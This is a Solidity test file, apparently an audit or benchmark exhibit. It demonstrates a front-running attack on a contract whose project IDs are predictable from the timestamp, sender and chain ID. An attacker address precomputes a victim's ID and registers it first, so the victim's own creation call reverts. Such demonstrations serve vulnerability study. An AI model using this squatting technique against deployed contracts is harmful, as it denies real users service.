// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victimA = address(0x1111);
        address victimB = address(0x2222);
        address attacker = address(0xBEEF);

        // Before: a legitimate user creates a project successfully.
        vm.prank(victimA);
        bool okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(blueprint.createProjectID, ())
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: predictable projectId = keccak(timestamp, msg.sender, chainid).
        // Attacker squats the exact projectId victimB would generate in this block.
        bytes32 pidB = keccak256(abi.encodePacked(block.timestamp, victimB, block.chainid));
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pidB, "param", "url");

        // After: victimB's fresh createProjectID now collides and reverts.
        vm.prank(victimB);
        bool okAfter = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeCall(blueprint.createProjectID, ())
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
